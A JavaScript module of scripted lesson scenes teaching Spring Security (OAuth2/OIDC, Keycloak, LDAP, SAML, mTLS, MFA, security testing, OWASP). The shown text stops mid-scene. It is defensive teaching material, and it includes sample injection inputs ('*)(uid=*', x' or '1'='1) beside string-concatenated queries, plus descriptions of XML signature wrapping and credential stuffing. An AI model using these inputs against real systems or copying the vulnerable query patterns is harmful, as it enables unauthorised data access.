// second half of the scenes of module 44 (imported by m44.js)
import { sc, qa, lesson } from './sc.js';
const Qn = 'The question', R = 'Rules';

const server = [
  sc(`s shop /v || w wiki /v || t time sheet /v || a app /v || r reports /v
      p five password tables /b || i identity provider /g
      e employee leaves /h`, [
    ['Five applications, five logins.', '-i,e, s~p, w~p, t~p, a~p, r~p'],
    ['Somebody leaves the company. Block them in five places.', '+e, e>p'],
    ['One is forgotten.', 'r:b'],
    ['One place that knows everybody.', 'p:d, +i, r:v'],
    ['All five ask there.', 's>i, w>i, t>i, a>i, r>i'],
    ['Block once: out everywhere.', 'e>i, i:g'],
  ]),
  sc(`d /.well-known/openid-configuration /h
      a /oauth2/authorize /v || t /oauth2/token /v || j /oauth2/jwks /v
      u /userinfo /v || i /oauth2/introspect /v || r /oauth2/revoke /v || l /connect/logout /v`, [
    ['One document describes all the rest.', '-a,t,j,u,i,r,l, ^d'],
    ['Where people log in.', 'd>>a'],
    ['Where code becomes token.', 'd>>t'],
    ['Public keys.', 'd>>j'],
    ['Who is it, is it still valid, take it back, log out.', 'd>>u, d>>i, d>>r, d>>l'],
    ['That is why one line is enough on the other side.', '^d, L0'],
  ], 'issuer-uri=https://auth.example'),
  sc(`s starter: oauth2-authorization-server /h
      a chain 1: protocol addresses /g || b chain 2: login page /v
      u users /v || c clients /v || k key /v
      r running /g`, [
    ['An issuer in one class.', '-a,b,u,c,k,r, L0'],
    ['A chain for the protocol …', 's>>a'],
    ['… and one for people.', 's>>b'],
    ['It needs three things from you.', '+u,c,k, u>b, c>a, k>a'],
    ['Starts.', 'a>>r'],
    ['Good for learning, for tests, and as a construction kit.', '^r'],
  ], 'spring-boot-starter-security-oauth2-authorization-server'),
  sc(`c %RegisteredClient;id=shop;secret={bcrypt}…;grants=code refresh;redirect=https://shop…/code/shop;scopes=openid orders:read;token life=10 min /g
      s shop /v`, [
    ['Each application gets an entry.', 's>c'],
    ['Its name and its secret. As a hash!', 'c.secret={bcrypt}…:h'],
    ['In which ways it may fetch tokens.', 'c.grants=code refresh:h'],
    ['Exactly this return address.', 'c.redirect=https://shop…/code/shop:h'],
    ['What it may ask for at most.', 'c.scopes=openid orders:read:h'],
    ['How long its tokens live.', 'c.token life=10 min:h'],
  ]),
  sc(`b browser /v || a issuer /g || c shop /h
      o >what happens:5:420`, [
    ['Not logged in.', 'b>a /authorize, o+=302 → /login'],
    ['Logged in: back with a code.', 'a>b, b>c, o+=302 → shop?code=x9&state=…'],
    ['The wrong secret for the code.', 'c>a!, o+=400 invalid_grant'],
    ['The right one.', 'c>a, a>c, o+=200 access + refresh + id token'],
    ['The same code once more?', 'c>a!, o+=400 invalid_grant'],
    ['A code works exactly once.', '^a'],
  ]),
  sc(`t %token;sub=ana;scope=orders:read;tenant=– /h
      z OAuth2TokenCustomizer /v || k signing /g || a API /g`, [
    ['The API needs to know which customer.', 't>a, a:b'],
    ['Shortly before signing you may add something.', 'a:v, ^z, L0'],
    ['tenant=acme.', 'z>t, t.tenant=acme:g'],
    ['Now sign. From here on nothing changes any more.', 't>k'],
    ['The API reads it without asking.', 'k>a, a:g'],
    ['Only a little: every token travels with every request.', '^t'],
  ], 'if (ACCESS_TOKEN.equals(ctx.getTokenType())) ctx.getClaims().claim("tenant", …)'),
  sc(`j JWT /v || o opaque: Zk81… /h
      a API checks by itself /g || i API asks the issuer /h
      x valid until it expires /b || y can be blocked at once /g`, [
    ['Two kinds of ticket.', '-a,i,x,y'],
    ['JWT: everything is written on it.', 'j>>a'],
    ['Fast, but not to be called back.', 'a>>x'],
    ['Opaque: only a number.', 'o>>i, L0'],
    ['One question each time. But blocked means blocked.', 'i>>y'],
    ['A gateway can translate: number outside, JWT inside.', '^o,j'],
  ], 'POST /oauth2/introspect   →   {"active": true, …}'),
  sc(`m %in memory;clients=shop;tokens=1200;key=random /b || r restart /b
      d <db> database /g || k key from the vault /g
      s1 server 1 /v || s2 server 2 /v`, [
    ['The demo keeps everything in memory.', '-d,k,r, s1~m'],
    ['Restart: a new key.', '+r, r>m, m.tokens=0:b, m.key=another random:b'],
    ['All tickets worthless. Everybody has to log in anew.', 's1:b'],
    ['And server 2 has a third key.', 's2:b'],
    ['Clients and tickets into the database.', '-r, m:d, +d, s1>d, s2>d, L0'],
    ['The key into a vault, the same for both.', '+k, k>s1, k>s2, s1,s2:g'],
  ], 'JdbcRegisteredClientRepository, JdbcOAuth2AuthorizationService'),
  sc(`s Spring Authorization Server /v || k Keycloak /g || c cloud service /h
      x construction kit: MFA and admin pages are your job || y finished product: you run it || z nothing to run: costs per user`, [
    ['Build or take?', '-x,y,z'],
    ['Maximum freedom, maximum work.', 's>>x'],
    ['Finished, with an interface. You run it.', 'k>>y'],
    ['Somebody else runs it.', 'c>>z'],
    ['For most: take. The protocol is the same.', '^k,c'],
    ['So you can change later. Only the issuer address is different.', 'L0'],
  ], 'issuer-uri=…'),
  sc(`r realm: shop /g
      u users /v || c clients /v || k keys /v || o roles /v
      q realm: staff /h || i https://sso.example/realms/shop /g`, [
    ['Keycloak has its own words.', '-q,i, ^r'],
    ['A realm: an area of its own.', 'r~u, r~c, r~k, r~o'],
    ['A second one knows nothing of the first.', '+q'],
    ['Client: an application. Not a customer!', '^c'],
    ['Each realm is an issuer.', 'r>>i, L0'],
  ], 'issuer-uri: https://sso.example/realms/shop'),
  sc(`t %token;realm_access.roles=staff;resource_access.shop.roles=refund /h
      s Spring: looks at “scope” /b || c converter of yours /g
      a ROLE_STAFF /g`, [
    ['Ana has the role staff. hasRole("STAFF"): 403!', '-c,a, s:b'],
    ['The role is there. Only nested, somewhere else.', 't.realm_access.roles=staff:h, t>s!'],
    ['Fetch it out yourself.', '+c, s:d, t>c'],
    ['Capitals and prefix.', 'c>>a, L0'],
    ['Roles for one application lie a floor lower.', 't.resource_access.shop.roles=refund:h'],
  ], 'jwt.getClaimAsMap("realm_access").get("roles")'),
  sc(`a Ana /v || s shop /h || w wiki /h
      p %identity provider;cookie=– /g`, [
    ['Ana opens the shop.', 'a>s, s>p who?'],
    ['Password. Once.', 'p>a!, a>p password, p.cookie=ana'],
    ['Back with a code. Inside.', 'p>s, s:g'],
    ['Now the wiki.', 'a>w, w>p who?'],
    ['The provider still knows her by its cookie.', 'p.cookie=ana:h'],
    ['Without a question: code. Inside.', 'p>w, w:g'],
    ['Single sign-on is one cookie, at the right place.', '^p'],
  ]),
  sc(`a Ana /v || s %shop;session=ana /h || w %wiki;session=ana /h
      p %identity provider;session=ana /g`, [
    ['Log out in the shop only: a click later she is inside again.', 'a>s, s.session=–, p>s!, s.session=ana:b'],
    ['Properly: also at the provider.', 's.session=–, s>p, p.session=–'],
    ['And the wiki? It has a session of its own.', 'w.session=ana:b'],
    ['The provider tells it, from server to server.', 'p>w logout_token'],
    ['Out.', 'w.session=–, L0'],
    ['If the wiki is just restarting, it does not hear it. So short sessions.', '^w'],
  ], 'http.oidcLogout(l -> l.backChannel(withDefaults()))'),
  qa('What is wrong?', [['invalid issuer', 'inside ≠ outside', 'Same address for all.'], ['all logged out after restart', 'key in memory', 'Vault.'], ['403 despite role', 'nested roles', 'Converter.'], ['inside again after logout', 'provider session', 'Log out there too.']], 'Issuer, clients, keys, sessions.'),
];

const enterprise = [
  sc(`c company: 8000 people /v || w Windows login /h || t your user table /b || d their directory /g || a your application /v`, [
    ['A large customer. First question from their IT:', '-t,d, ^c'],
    ['“Our people log in with their Windows account.”', '^w'],
    ['8,000 users in YOUR table? Nobody will look after that.', '+t, t:b'],
    ['Who leaves is still in there a year later.', '^t'],
    ['Ask THEIR directory.', '-t, +d, a>d, d>a'],
    ['Two old, widespread ways: LDAP and SAML.', '^d'],
  ]),
  sc(`r dc=acme dc=example /v
      p ou=people /h || g ou=groups /h
      a uid=ana /g || b uid=bob /g || e cn=admins /v
      n uid=ana ou=people dc=acme dc=example /d`, [
    ['A directory is a tree.', '-p,g,a,b,e,n, ^r'],
    ['Branches.', 'r>>p, r>>g'],
    ['Leaves: people.', 'p>>a, p>>b'],
    ['Groups list their members.', 'g>>e, e~a'],
    ['The full name: from the leaf to the root.', '+n, ^a,p,r'],
    ['Made for much reading and little writing.', '^r, L0'],
  ], '(&(objectClass=person)(uid=ana))'),
  sc(`a your application /v || t own table: hash /d || d directory /g
      s 1 search ana /h || b 2 log in as ana with pw /h
      y worked /g || n error 49 /b`, [
    ['With your own table: load the hash and compare.', '-s,b,y,n, a>t'],
    ['With LDAP you never get a hash.', 't:d, ^d'],
    ['First look for who ana is.', '+s, a>d'],
    ['Then try to log in THERE, as her, with her password.', '+b, a>d uid=ana + pw'],
    ['Worked? Then it was right.', 'd>>y'],
    ['Otherwise not.', 'd>>n!, L0'],
  ], 'BindAuthenticator'),
  sc(`d directory: ana /v || g group admins /h || h group Developers /h
      p populator /v || r ROLE_ADMINS /g || q ROLE_DEVELOPERS /g
      m mapping: Developers → CAN_DEPLOY /g`, [
    ['Which groups is ana in?', '-r,q,m, d>g, d>h'],
    ['Capitals, ROLE_ in front.', 'g>p, p>>r'],
    ['The same.', 'h>p, p>>q'],
    ['Quick. But now their department names stand in your code.', 'q:b'],
    ['Renamed there: broken here.', 'h=group Engineering:b'],
    ['Better a table that translates.', '+m, q:d, L0'],
  ], 'DefaultLdapAuthoritiesPopulator'),
  sc(`e name: ana · password: (empty) /b || s directory /h
      o “bind worked” /b || w welcome! /b
      i name: *)(uid=* /b || f (uid=*)(uid=*) /b`, [
    ['Two holes in home-made code.', '-o,w,i,f, e>s'],
    ['An empty password: many servers say “fine, anonymous then”.', 's>>o'],
    ['And the code takes it for a success.', 'o>>w!'],
    ['Second: characters that belong to the filter.', '+i, i>>f!'],
    ['Fits everybody.', '^f, L0!'],
    ['Spring checks both. Do not build it yourself.', 'L1, e,i:d, o,w,f:d'],
  ], '"(uid=" + name + ")"\nLdapQueryBuilder.query().where("uid").is(name)'),
  sc(`l OpenLDAP: uid /v || a AD: sAMAccountName /h
      g groups as entries /v || m memberOf on the user /h
      s first search; then log in /v || b log in directly: ana@acme.example /g`, [
    ['Active Directory: similar, but other names.', '-g,m,s,b'],
    ['The login name.', '^l,a'],
    ['Groups hang on the user.', 'l>>g, a>>m'],
    ['No search user needed.', 'g>>s, m>>b, L0'],
    ['Groups within groups? A special query.', '^m'],
    ['Errors are numbers: 52e wrong password, 533 disabled.', 'L1'],
  ], 'new ActiveDirectoryLdapAuthenticationProvider("acme.example", "ldaps://dc1…")\nAcceptSecurityContext error, data 52e'),
  sc(`a application /v || n network /b || d directory /g
      p password /b || k ldaps + company CA /g || t time limit /g`, [
    ['Port 389: the password goes over the line readable.', '-p,k,t, a>n, n>d, +p'],
    ['Anybody in the network can read along.', 'n:b'],
    ['ldaps, and trust the company’s own certificate.', '-p, +k, n:g, L0'],
    ['Without a time limit a dead directory blocks all threads.', 'd:b, a>d!'],
    ['So set one.', '+t, L1'],
    ['And two addresses, in case one is being serviced.', 'd:g'],
  ], 'PKIX path building failed   → CA is missing in the trust store\ncom.sun.jndi.ldap.connect.timeout=2000'),
  sc(`b browser /v || s your application: SP /h || i company: IdP /g
      r AuthnRequest /h || a assertion: XML signed /g`, [
    ['SAML: from 2005, speaks XML. The dance is familiar.', '-r,a, b>s'],
    ['You send the browser off with a request.', 's>>r, r>b, b>i'],
    ['It logs in there.', '^i'],
    ['Back with a signed statement.', 'i>>a, a>b'],
    ['Through the browser, as a form.', 'b>s'],
    ['Your application checks the seal and creates a session.', 's:g, L0'],
  ], '/login/saml2/sso/{registrationId}'),
  sc(`o signed: ana ✓ /g || f inserted: admin /b
      c checker: finds a valid seal /h || r reader: takes the first name /h
      x admin is in /b`, [
    ['The seal is right, and still the wrong one gets in?', '-f,x, o>c'],
    ['The attacker leaves the real part and pushes in a second one.', '+f'],
    ['The checker finds the genuine part: valid.', 'o>c, c:g'],
    ['The reader takes the first name it finds.', 'f>r!, r:b'],
    ['Admin.', 'r>>x!'],
    ['Read ONLY what was signed. And do not build it yourself.', 'x:d, r:g, o>r, L0'],
  ], 'XML signature wrapping'),
  sc(`a your metadata /v || i their metadata /g
      s saml2Login /h
      c clock 3 min off /b || h address behind the proxy: http /b || n name field empty /b`, [
    ['Five lines, once both sides have exchanged metadata.', '-c,h,n, i>s, s>a, L0'],
    ['And then it does not work.', 's:b'],
    ['The clocks differ: “not valid yet”.', '+c, c>s!'],
    ['Behind the proxy your address is suddenly http.', '+h, h>s!'],
    ['Each company calls the fields differently.', '+n, n>s!'],
    ['Have an example shown to you first.', 's:g'],
  ], 'http.saml2Login(withDefaults()).saml2Metadata(withDefaults())'),
  sc(`c %client;key store=my card;trust store=server CA /v || s %server;key store=my card;trust store=client CA /g`, [
    ['Ordinary HTTPS: only the server shows its card.', 's>c card'],
    ['The client looks: do I trust the issuer?', 'c.trust store=server CA:h'],
    ['mTLS: now the other way round too.', 'c>s card'],
    ['The server looks as well.', 's.trust store=client CA:h'],
    ['Both know who they are talking to. No password.', 'c,s:g'],
    ['Two stores: who am I, and whom do I trust.', 'L0'],
  ], 'client-auth: need      http.x509(withDefaults())'),
  sc(`a 100 services /v || b 100 certificates /h || e expire on Sunday /b
      m service mesh or cert-manager /g || p proxy: X-Client-Cert /b`, [
    ['The code is the easy part.', '-b,e,m,p, L0'],
    ['Each service needs a certificate.', 'a>>b'],
    ['Each one expires.', 'b>>e!'],
    ['Renew automatically, days, not years.', 'e:d, +m, m>b, b:g'],
    ['If a proxy ends the TLS, the name comes as a header.', '+p'],
    ['Then nobody else may be able to set this header!', 'p:b'],
  ], 'spring.ssl.bundle.jks.server.reload-on-update=true'),
  sc(`a new; employees /v || b customer insists on SAML /h || c internal tool; no IdP /v || d service to service /h
      w OIDC /g || x broker: SAML in and OIDC out /g || y LDAP /h || z mTLS or tokens /g`, [
    ['What when?', '-w,x,y,z'],
    ['New things: OIDC.', 'a>>w'],
    ['Let a broker translate. Your application speaks only one language.', 'b>>x'],
    ['Only a directory is there.', 'c>>y'],
    ['Machines among themselves.', 'd>>z'],
  ]),
  qa('What does the error mean?', [['PKIX path building failed', 'CA missing', 'Trust store.'], ['AD 52e', 'wrong password', '533: disabled.'], ['audience mismatch', 'wrong address', 'Look at the proxy.'], ['not yet valid', 'clocks', 'NTP.']], 'Directory → identity provider → application.'),
];

const mfa = [
  sc(`f small forum: hacked /b || l list: ana + password /b || r program /b
      s your shop /g || a Ana’s account /g`, [
    ['Ana used the same password in a small forum.', '-l,r, ^f'],
    ['The forum gets hacked.', 'f>>l!'],
    ['A program tries out the list everywhere.', 'l>>r, r>s'],
    ['With you it fits!', 's>a!, a:b'],
    ['The password was right. But it was not Ana.', '^a, L0!'],
    ['One proof is not enough.', '^s'],
  ], 'credential stuffing'),
  sc(`w know: password PIN /v || h have: phone key card /h || i are: finger face /g
      a password + PIN /b || b password + phone /g`, [
    ['Three kinds of proof.', '-a,b'],
    ['Something in your head.', '^w'],
    ['Something in your pocket.', '^h'],
    ['Something about you.', '^i'],
    ['Password plus PIN? Twice the same kind. One phishing page takes both.', '+a, a:b'],
    ['Two DIFFERENT kinds. That is what counts.', '+b, b:g'],
  ]),
  sc(`k common secret /h
      p %phone;30 s step=59012345;code=– /v || s %server;30 s step=59012345;code=– /g`, [
    ['The phone shows six digits. Without internet!', '^p'],
    ['Once, by QR code, both got the same secret.', 'k>p, k>s, L0'],
    ['Both look at the clock.', 'p.30 s step=59012345:h, s.30 s step=59012345:h'],
    ['Secret and time through the same calculation.', 'p.code=492 039, s.code=492 039'],
    ['The same number on both sides.', 'p>s 492 039, s:g'],
    ['Thirty seconds later another one.', 'p.30 s step=59012346, p.code=118 204, s.30 s step=59012346, s.code=118 204'],
  ], 'otpauth://totp/Shop:ana?secret=…'),
  sc(`a −30 s /v || b now /g || c +30 s /v
      u %used;last step=– /h || t attempts /b || l limit /g`, [
    ['Three details that tutorials leave out.', '-u,t,l, ^b'],
    ['The phone is 20 seconds fast. Allow one step on each side.', 'a,c:g'],
    ['More makes guessing easier.', '^a,b,c'],
    ['Somebody reads along and uses the code again. Remember the last step!', '+u, u.last step=59012345'],
    ['Six digits: a million. A computer has that quickly.', '+t, t>b!'],
    ['So limit the attempts.', '+l, t>l!, t:d, L0'],
  ], 'if (step <= lastUsedStep) reject'),
  sc(`a Ana: e-mail address /v || s server /g || m mail: link with token /h
      t %token;value=long and random;valid=5 min;used=no /v`, [
    ['Without a password: a link by e-mail.', '-m,t, a>s'],
    ['A long random value. Stored, briefly valid.', 's>>t'],
    ['Off to HER mailbox.', 's>>m, m>a'],
    ['She opens it: so she has the mailbox.', 'a>s token, s:g'],
    ['Used. Once is enough.', 't.used=yes:b'],
    ['Mail scanners open links too! So a button on the page.', '^m, L0'],
  ], 'http.oneTimeTokenLogin(withDefaults())'),
  sc(`p password ✓ /v || o code ✓ /h
      a %Ana;factors=– /g
      x page: needs both /h || y inside /g`, [
    ['Each login leaves a stamp.', '-y'],
    ['Password: the first.', 'p>a, a.factors=PASSWORD'],
    ['Not enough yet. Spring sends her to the second page.', 'a>x!'],
    ['Code: the second.', 'o>a, a.factors=PASSWORD + OTT:g'],
    ['Inside.', 'a>x, x>>y'],
    ['One annotation. Formerly a filter of your own.', 'L0'],
  ], '@EnableMultiFactorAuthentication(authorities = { FACTOR_PASSWORD, FACTOR_OTT })'),
  sc(`a ana /g || n nobody /b || s server /h
      x 302 /login/ott /g || y 302 /login/ott /g
      m $mails sent=0`, [
    ['A token for ana, and one for somebody who does not exist.', '-x,y, a>s, n>s'],
    ['Both times the same answer. Good!', 's>>x, s>>y'],
    ['Nobody finds out who is a customer.', '^x,y'],
    ['But look at the counter: 2.', 'm=2:b'],
    ['A mail was sent for “nobody” as well. Anybody could trigger mails.', '^m'],
    ['Look the user up in the handler, and limit it.', 'm=1:g, L0'],
  ], 'if (users.exists(token.getUsername())) mail.send(…)'),
  sc(`p phone: private key /g || s server: public key /v
      c challenge 8f3a /h || e phishing page /b`, [
    ['A pair of keys, for exactly this page.', '-c,e'],
    ['The private one never leaves the phone.', '^p'],
    ['The server sends something random.', 's>>c, c>p'],
    ['Finger on it. The phone signs.', 'p>s signature, s:g'],
    ['A copied page with another address? The phone has no key for it.', '+e, e>p!'],
    ['And stolen from the server: public keys. Worthless.', '^s, L0'],
  ], 'passkey = WebAuthn / FIDO2'),
  sc(`a answer of the phone /h
      c challenge ✓ /v || o origin ✓ /v || r rpId ✓ /v
      u person present ✓ /v || s signature ✓ /v || n counter ✓ /v`, [
    ['One click. Six checks behind it.', '-c,o,r,u,s,n, ^a'],
    ['The question just asked, valid once.', '+c, c:g'],
    ['Really from your page?', '+o, o:g'],
    ['For your domain?', '+r, r:g'],
    ['Was somebody there, finger or PIN?', '+u, u:g'],
    ['Signature with the stored key.', '+s, s:g'],
    ['Counter smaller than before? Perhaps a copy.', '+n, n:g, L0'],
  ], 'signature over authenticatorData + hash(clientData)'),
  sc(`h http.webAuthn(…) /h
      p %settings;rpId=shop.example;origins=https://shop.example /v
      b button on the login page /g || r page to register /g || d <db> table of keys /v`, [
    ['One call and one dependency.', '-b,r,d, L0'],
    ['For which domain. Choose well: later it cannot be changed.', 'p.rpId=shop.example:h'],
    ['The button is there.', 'h>>b'],
    ['The page to register too.', 'h>>r'],
    ['Default: in memory. For real: into a table.', 'h>>d, L1'],
    ['Only works with HTTPS. localhost is the exception.', '^p'],
  ], 'http.webAuthn(w -> w.rpName("Shop").rpId("shop.example").allowedOrigins("https://shop.example"))\nJdbcUserCredentialRepository'),
  sc(`p phone in the lake /b || a account /g
      s support: friendly call /b || c recovery codes: once each /g || k second passkey /g`, [
    ['The phone lies in the lake.', '-s,c,k, p/a, a:h'],
    ['Support switches off the second factor after a nice phone call?', '+s, s>a!'],
    ['Then the attackers phone support.', 'a:b'],
    ['Ten codes, on paper. Store them as hashes.', '-s, +c, c>a, a:g'],
    ['And a second device from the beginning.', '+k, k>a'],
    ['The emergency exit is as strong as the login should be.', '^c,k'],
  ]),
  sc(`r read news /g || d change password /b || p pay /b
      l logged in this morning /v || f second factor: just now /g`, [
    ['A code just to read the news? No.', '-f, l>r'],
    ['Change the password? More is needed there.', 'l>d!'],
    ['Ask again: now.', '+f, f>d, d:g'],
    ['Pay: the same.', 'f>p, p:g'],
    ['And how fresh must it be? Five minutes, say.', '^f, L0'],
  ], '.requestMatchers("/pay/**").access(hasFactor(FACTOR_OTT).validDuration(ofMinutes(5)))'),
  sc(`c private customers /v || e employees /h || a admins /b
      x password; passkey offered; else mail code /g || y passkey compulsory /g || z two security keys /g
      s SMS /d`, [
    ['Strong enough, and still usable.', '-x,y,z,s'],
    ['Customers: offer it, do not force it.', 'c>>x'],
    ['Employees: compulsory.', 'e>>y'],
    ['Admins: the strongest, and two of them.', 'a>>z'],
    ['SMS: numbers can be taken over. Better than nothing.', '+s'],
  ]),
  qa('And if the table is stolen?', [['password hashes', 'can be cracked', 'Slowly.'], ['TOTP secrets', 'usable at once', 'So encrypt them.'], ['public keys', 'worthless', 'That is the point.']], 'Two kinds, limited attempts, a good emergency exit.'),
];

const testing = [
  sc(`r1 DELETE: STAFF /g
      r2 /books/**: authenticated /v
      t 800 tests ✓ /g || c any customer /h || b all books /g`, [
    ['Somebody moves a line. It is tidier that way.', '^r1,r2'],
    ['Swapped.', 'r1=/books/**: authenticated:h, r2=DELETE: STAFF:d'],
    ['All 800 tests green.', '^t'],
    ['Three weeks later: every customer can delete.', 'c>b!, b:b'],
    ['Nobody had ever tested who may NOT.', 't:b'],
    ['Such a test takes three lines.', 'L0'],
  ], 'mvc.perform(delete("/books/1").with(user("bob"))).andExpect(status().isForbidden())'),
  sc(`a @WithMockUser /v || b .with(user("ana")) /h || c real login /g
      x before the test; also without the web || y for this one request || z the whole way`, [
    ['Three ways of being somebody in a test.', '-x,y,z'],
    ['An annotation.', 'a>>x, L0'],
    ['Attached to one request.', 'b>>y, L1'],
    ['Really with name and password. Slow, but honest.', 'c>>z, L2'],
    ['Mostly the first two.', '^a,b'],
  ], '@Test @WithMockUser(roles = "STAFF")\nmvc.perform(get("/books").with(user("ana").roles("USER")))\nmvc.perform(formLogin().user("ana").password("pw"))'),
  sc(`h |anonymous|USER|STAFF /d
      a GET /books|?|?|?
      b POST /books|?|?|?`, [
    ['For each path three questions.', ''],
    ['Who is nobody? 401.', 'b1=401:b'],
    ['Wrong role? 403.', 'b2=403:b'],
    ['Right role? 201.', 'b3=201:g'],
    ['Reading is allowed for all.', 'a1=200:g, a2=200:g, a3=200:g'],
    ['The two NOs are the important ones.', '^b1,b2'],
  ]),
  sc(`t test: authorities = "STAFF" /b || r rule: hasRole("STAFF") = ROLE_STAFF /h
      x expected 200 but was 403 /b || g test: roles = "STAFF" /g`, [
    ['Role right, rule right. Red.', '-x,g, L0!'],
    ['The rule looks for ROLE_STAFF.', '^r'],
    ['The test user has STAFF.', 't>r!, r>>x'],
    ['roles puts the prefix in front.', '+g, t:d, g>r, L1'],
    ['Green.', 'x=200:g'],
  ], '@WithMockUser(authorities = "STAFF")\n@WithMockUser(roles = "STAFF")'),
  sc(`t test: POST as STAFF /v || c CsrfFilter /h || a authorization /g
      x 403 /b || y 201 /g`, [
    ['User right, rule right, and still 403.', '-x,y, t>c'],
    ['The token is missing. It never got to the rule.', 'c>>x!, a:d'],
    ['An hour gone.', 't:b'],
    ['Attach one.', '-x, t:g, t>c token, c>a, L0'],
    ['201.', 'a:g, a>>y'],
    ['Careful: a “403 expected” test without csrf() is green for the wrong reason!', '^c'],
  ], 'mvc.perform(post("/books").with(csrf()))'),
  sc(`t test /v || p proxy: @PreAuthorize /h || s prices.change(5) /g
      u %who;authority=price:write /v`, [
    ['Without the web: straight to the bean.', 't>p'],
    ['Has the right: works.', 'p>s, s:g, L0'],
    ['Without it.', 'u.authority=(none):b'],
    ['Exception expected, exception came.', 't>p, p>t! AuthorizationDenied, s:d, L1'],
    ['Create the object with new: no proxy, no guard. Test worthless!', 'p:b'],
  ], '@WithMockUser(authorities = "price:write")\nassertThrows(AuthorizationDeniedException.class, () -> prices.change(5))'),
  sc(`j .with(jwt()) /g || d JwtDecoder /d || c %context;who=ana;scope=orders:read /g || a controller /v`, [
    ['The API expects a token. Make one, sign it?', '^d'],
    ['Not needed. A finished one is put in.', 'j>c, L0'],
    ['The decoder is not even asked.', 'd:d'],
    ['Off to the controller.', 'c>a, a:g'],
    ['With other rights: 403.', 'c.scope=(none):b, c>a!, a:b, L1'],
    ['But: your converter does not run like this unless you hand it in.', '^j'],
  ], 'jwt().authorities(new SimpleGrantedAuthority("SCOPE_orders:read"))\nstatus().isForbidden()'),
  sc(`h Authorization: Bearer good /h || f filter /v || d stub JwtDecoder /g || c converter /v || a answer /g`, [
    ['Then the real chain should run once.', 'h>f'],
    ['Only the last piece is replaced: the decoder.', 'f>d, L0'],
    ['“good”: here is the content.', 'd>c'],
    ['Your converter really works.', 'c>a, a=200:g'],
    ['Anything else.', 'h=Authorization: Bearer junk:b, h>f, f>d, d>f!, a=401:b'],
    ['And once with a key of your own: aud, exp, iss.', '^d'],
  ], '@Bean JwtDecoder decoder() { return t -> { if (!t.equals("good")) throw new BadJwtException("…"); … }; }'),
  sc(`m @WithMockUser /b || s @WithShopUser(tenant = "acme") /g
      f factory /h || u %ShopUser;name=ana;tenant=acme /g || c controller(ShopUser u) /v`, [
    ['Your code expects its own user class.', '-s,f,u, m>c! null, c:b'],
    ['The ready-made one does not fit.', 'm:d'],
    ['An annotation of your own …', '+s, L0'],
    ['… and a factory that builds the user from it.', 's>>f, f>>u'],
    ['Fits.', 'u>c, c:g'],
    ['Now also the test: tenant other must not see anything.', 'u.tenant=other:b, u>c!'],
  ], '@WithSecurityContext(factory = ShopUserFactory.class)'),
  sc(`h |nobody|USER|STAFF|ADMIN /d
      a GET /books|200|200|200|200
      b POST /books|401|403|201|201
      c DELETE /books/1|401|403|403|204
      e GET /admin|401|403|403|200`, [
    ['One table for everything.', '^h'],
    ['Each cell is a test.', 'a1:g, a2:g, a3:g, a4:g'],
    ['Go through.', 'b1:b, b2:b, b3:g, b4:g'],
    ['And on.', 'c1:b, c2:b, c3:b, c4:g'],
    ['The line from the beginning swapped: one cell turns red at once.', 'c2=204 ?!:b'],
    ['It is documentation as well. Even the boss can read it.', 'c2=403:g, e1:b, e2:b, e3:b, e4:g'],
  ]),
  sc(`m RequestMappingHandlerMapping /h
      a /books /g || b /orders /g || c /forgotten /b
      t %table;/books=✓;/orders=✓;forgotten=?       /v`, [
    ['The table knows what you thought of. And tomorrow’s endpoint?', '-c, ^t'],
    ['Spring knows ALL of them.', 'm>a, m>b, L0'],
    ['Loop through and compare.', 'a>t, b>t'],
    ['Somebody adds one.', '+c, m>c'],
    ['Not in the table: red.', 'c>t!, t.forgotten=missing:b'],
    ['Nobody can forget it any more.', 't:b'],
  ], 'mapping.getHandlerMethods().keySet()'),
  sc(`m MockMvc: no server; no browser /v
      a cookie attributes /b || b CORS in the browser /b || c proxy in front /b || d TLS /b
      r a few tests on a real port /g`, [
    ['What does it not see?', '-a,b,c,d,r'],
    ['Whether Secure and SameSite are right.', '+a, m>a!'],
    ['Whether the browser plays along.', '+b, m>b!'],
    ['What the proxy does to the address.', '+c, m>c!'],
    ['TLS.', '+d, m>d!'],
    ['For that a few real ones. Not many.', '+r, r>a, r>c, a,c:g'],
  ]),
  sc(`a matrix: 200 cells~420 /g
      b two per @PreAuthorize~260 /v
      c foreign data: 404~170 /h
      d real port~90 /v`, [
    ['A sensible mixture.', '-b,c,d'],
    ['The matrix: a few seconds, because everything starts only once.', '^a'],
    ['For each protected method: allowed and denied.', '+b'],
    ['For each kind of data: somebody else’s.', '+c'],
    ['And a handful for real.', '+d'],
  ]),
  qa('Red, but why?', [['POST always 403', 'csrf() missing', 'Before the rule.'], ['role right, still 403', 'authorities ≠ roles', 'Prefix.'], ['@PreAuthorize without effect', 'new instead of bean', 'Or not switched on.'], ['foreign data', 'expect 404', 'Test that too.']], 'Test above all who may NOT.'),
];

const owasp = [
  sc(`d front door: passkeys; mTLS; short tokens /g || a Ana /v
      l /orders/1001 → /orders/1002 /h || o Bob’s order /b`, [
    ['The front door is excellent.', '-o, ^d'],
    ['Ana is inside, quite properly.', 'a>d'],
    ['She changes one digit in the address.', '^l'],
    ['Bob’s order.', 'l>>o!'],
    ['No password cracked, no token forged.', 'L0!'],
    ['Nobody asked whether it is hers. Line 47.', '^o'],
  ], 'return orders.findById(id);     // line 47'),
  sc(`a 1 Broken Access Control /b
      b 2 Misconfiguration /b
      c 3 Supply chain /h
      d 4 Cryptography · 5 Injection /h
      e 6 Design · 7 Login /v
      f 8 Integrity · 9 Logging · 10 Errors /v`, [
    ['The ten most frequent kinds.', '-b,c,d,e,f'],
    ['In front for years: nobody checks who may do what.', '^a'],
    ['Left open what should be shut.', '+b'],
    ['Foreign code in your house.', '+c'],
    ['Old acquaintances.', '+d'],
    ['And the rest. You know most of them already.', '+e,f'],
  ]),
  sc(`i x\' or \'1\'=\'1 /b
      b "… owner = \'" + i + "\'" /b || g owner = ? /g
      r all rings; Bob’s too /b || n 0 rows /g`, [
    ['Somebody types this into the search.', '-r,n'],
    ['Glued together: “or 1 = 1”. Always true.', 'i>b, b:b'],
    ['Everything comes out.', 'b>>r!, L0!'],
    ['As a parameter it is only a strange name.', 'i>g, L1'],
    ['Nobody is called that.', 'g>>n'],
    ['The same in JPQL, shell commands, LDAP, logs.', '^g'],
  ], '"select … where owner = \'" + owner + "\'"\ndb.sql("select … where owner = :o").param("o", owner)'),
  sc(`a Ana /v || u GET /orders/2 /h || c authenticated() ✓ /b || o order 2: Bob /b
      q findByIdAndOwner(2 ana) /g || n 404 /g`, [
    ['The number comes from the user.', '-q,n, a>u'],
    ['Logged in? Yes.', 'u>c, c:g'],
